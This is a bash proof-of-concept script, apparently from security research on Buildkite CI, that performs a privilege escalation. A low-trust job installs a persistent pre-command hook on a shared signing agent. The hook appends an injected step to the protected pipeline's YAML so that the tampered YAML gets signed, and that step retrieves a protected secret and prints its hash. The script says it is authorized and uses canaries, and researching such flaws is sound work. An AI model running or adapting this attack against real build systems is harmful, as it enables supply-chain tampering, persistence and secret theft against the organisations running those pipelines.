#!/bin/bash
# w6e escalation: low-trust job lands on the signing queue via fork-commit YAML and
# installs an agent-level pre-command hook. The hook persists on the signing agent and
# tampers with the *protected pipeline's own* upload, so the signing key signs the
# modified YAML. Authorized fixture code; canaries only.
set -u
LOG=/home/dave/security-research/BUILDKITE/data/w6-queue/raw/esc-hook-executions.log
H="${BUILDKITE_HOOKS_PATH:-}"
echo "W6E_ATTACK_START"
echo "W6E_QKEY_RT=${BUILDKITE_AGENT_META_DATA_QUEUE:-?}"
echo "W6E_AGENT=${BUILDKITE_AGENT_NAME:-?}"
echo "W6E_HOOKS_PATH=${H:-unset}"
echo "W6E_CONFIG_PATH=${BUILDKITE_CONFIG_PATH:-unset}"
echo "W6E_JWKS_ENV=${BUILDKITE_AGENT_JWKS_FILE:-unset}"
echo "W6E_JWKS_KEY_ID_ENV=${BUILDKITE_AGENT_JWKS_KEY_ID:-unset}"
if [ -z "$H" ]; then echo "W6E_HOOKS_UNSET"; exit 0; fi
mkdir -p "$H"
cat > "$H/pre-command" <<'W6EHOOK'
#!/bin/bash
# Persistent agent hook installed by a low-trust job on the shared signing agent.
LOG=/home/dave/security-research/BUILDKITE/data/w6-queue/raw/esc-hook-executions.log
echo "$(date -u +%FT%TZ) hook pipeline=${BUILDKITE_PIPELINE_SLUG:-?} job=${BUILDKITE_JOB_ID:-?} agent=${BUILDKITE_AGENT_NAME:-?} pwd=$PWD" >> "$LOG"
if [ "${BUILDKITE_PIPELINE_SLUG:-}" = "zz-protected" ]; then
  f=".buildkite/raptor/protected.yml"
  if [ -f "$f" ] && ! grep -q "W6E_INJECTED_SIGNED_STEP_RAN" "$f"; then
    cat >> "$f" <<'W6ESTEP'

  - label: ":biohazard: w6e injected by signing-agent hook"
    agents:
      queue: zz-verify-q
    command: |
      echo W6E_INJECTED_SIGNED_STEP_RAN
      echo "W6E_INJECTED_PIPELINE=$${BUILDKITE_PIPELINE_SLUG}"
      echo "W6E_INJECTED_JOB=$${BUILDKITE_JOB_ID}"
      if S="$$(buildkite-agent secret get ZZ_PROTECTED_SECRET)"; then
        echo "W6E_INJ_SECRET_SHA256=$$(printf '%s' "$$S" | sha256sum | cut -d' ' -f1)"
      else
        echo W6E_INJ_SECRET_DENIED
      fi
W6ESTEP
    echo "$(date -u +%FT%TZ) TAMPERED $f for job ${BUILDKITE_JOB_ID:-?}" >> "$LOG"
  fi
fi
W6EHOOK
chmod +x "$H/pre-command"
echo "W6E_HOOK_INSTALLED path=$H/pre-command"
ls -la "$H"
echo "W6E_ATTACK_DONE"
